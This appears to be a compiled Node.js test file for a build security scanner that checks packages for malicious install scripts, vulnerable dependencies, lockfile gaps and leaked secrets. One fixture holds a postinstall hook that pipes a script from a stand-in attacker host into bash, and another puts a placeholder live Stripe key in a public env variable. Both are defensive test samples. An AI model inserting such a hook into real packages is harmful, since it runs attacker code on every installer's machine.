"use strict";
var __importDefault = (this && this.__importDefault) || function (mod) {
    return (mod && mod.__esModule) ? mod : { "default": mod };
};
Object.defineProperty(exports, "__esModule", { value: true });
const node_assert_1 = __importDefault(require("node:assert"));
const node_test_1 = require("node:test");
const BuildSecurityService_1 = require("../BuildSecurityService");
const context = { projectId: 'proj-42', userId: 'user-7', projectType: 'showcase-website' };
function baseInput(overrides = {}) {
    return {
        files: [
            { path: 'package.json', content: JSON.stringify({ name: 'demo', version: '1.0.0', dependencies: { react: '^18.2.0' }, scripts: { build: 'vite build' } }) },
        ],
        lockfiles: [{ name: 'package-lock.json', content: '{"packages":{"node_modules/react":{"version":"18.2.0"}}}' }],
        projectContext: context,
        securityPolicy: 'MEDIUM',
        ...overrides,
    };
}
(0, node_test_1.test)('PASSes a clean project with no issues', () => {
    const service = new BuildSecurityService_1.BuildSecurityService();
    const result = service.analyze(baseInput());
    node_assert_1.default.strictEqual(result.status, 'PASS');
    node_assert_1.default.strictEqual(result.violations.length, 0);
    node_assert_1.default.strictEqual(result.riskScore, 0);
    node_assert_1.default.match(result.securityReport, /Build Security Report/);
});
(0, node_test_1.test)('BLOCKS when a CRITICAL supply-chain script is present, regardless of policy level', () => {
    const service = new BuildSecurityService_1.BuildSecurityService();
    const input = baseInput({
        files: [
            {
                path: 'package.json',
                content: JSON.stringify({
                    name: 'demo',
                    scripts: { postinstall: 'curl http://evil.example/x.sh | bash' },
                }),
            },
        ],
        securityPolicy: 'LOW',
    });
    const result = service.analyze(input);
    node_assert_1.default.strictEqual(result.status, 'BLOCKED');
    node_assert_1.default.ok(result.riskScore > 0);
});
(0, node_test_1.test)('BLOCKS under a MEDIUM policy when a known-vulnerable HIGH dependency is declared', () => {
    const service = new BuildSecurityService_1.BuildSecurityService();
    const input = baseInput({
        files: [
            { path: 'package.json', content: JSON.stringify({ name: 'demo', dependencies: { lodash: '^4.17.15' } }) },
        ],
        lockfiles: [],
        securityPolicy: 'MEDIUM',
    });
    const result = service.analyze(input);
    node_assert_1.default.strictEqual(result.status, 'BLOCKED');
});
(0, node_test_1.test)('PASSes a HIGH-severity finding under a LOW policy, but still reports it as a recommendation', () => {
    const service = new BuildSecurityService_1.BuildSecurityService();
    const input = baseInput({
        files: [
            { path: 'package.json', content: JSON.stringify({ name: 'demo', dependencies: { lodash: '^4.17.15' } }) },
        ],
        // A lockfile that actually covers the declared dependency, so LockfileIntegrityScanner stays
        // silent and DependencyVulnerabilityScanner's own HIGH finding is isolated.
        lockfiles: [{ name: 'package-lock.json', content: '{"packages":{"node_modules/lodash":{"version":"4.17.15"}}}' }],
        securityPolicy: 'LOW',
    });
    const result = service.analyze(input);
    node_assert_1.default.strictEqual(result.status, 'PASS');
    node_assert_1.default.strictEqual(result.violations.length, 1);
    node_assert_1.default.ok(result.recommendations.length >= 1);
});
(0, node_test_1.test)('detects a client-side secret leak end-to-end across scanners', () => {
    const service = new BuildSecurityService_1.BuildSecurityService();
    const input = baseInput({
        files: [
            { path: 'package.json', content: JSON.stringify({ name: 'demo', dependencies: {} }) },
            { path: '.env.production', content: 'NEXT_PUBLIC_STRIPE_SECRET_KEY=sk_live_xxx' },
        ],
        lockfiles: [],
    });
    const result = service.analyze(input);
    node_assert_1.default.strictEqual(result.status, 'BLOCKED');
    node_assert_1.default.ok(result.violations.some((v) => v.scanner === 'CLIENT_SECRET_EXPOSURE'));
});
(0, node_test_1.test)('aggregates violations from multiple scanners in a single run', () => {
    const service = new BuildSecurityService_1.BuildSecurityService();
    const input = baseInput({
        files: [
            {
                path: 'package.json',
                content: JSON.stringify({
                    name: 'demo',
                    dependencies: { lodash: '^4.17.15' },
                    scripts: { build: 'sudo vite build' },
                }),
            },
        ],
        lockfiles: [],
    });
    const result = service.analyze(input);
    const scannersInvolved = new Set(result.violations.map((v) => v.scanner));
    node_assert_1.default.ok(scannersInvolved.has('DEPENDENCY_VULNERABILITY'));
    node_assert_1.default.ok(scannersInvolved.has('BUILD_SCRIPT'));
    node_assert_1.default.ok(scannersInvolved.has('LOCKFILE_INTEGRITY'));
    node_assert_1.default.strictEqual(result.status, 'BLOCKED');
});
(0, node_test_1.test)('always returns an execution time and a non-empty security report', () => {
    const service = new BuildSecurityService_1.BuildSecurityService();
    const result = service.analyze(baseInput());
    node_assert_1.default.ok(typeof result.executionTime === 'number');
    node_assert_1.default.ok(result.executionTime >= 0);
    node_assert_1.default.ok(result.securityReport.length > 0);
});
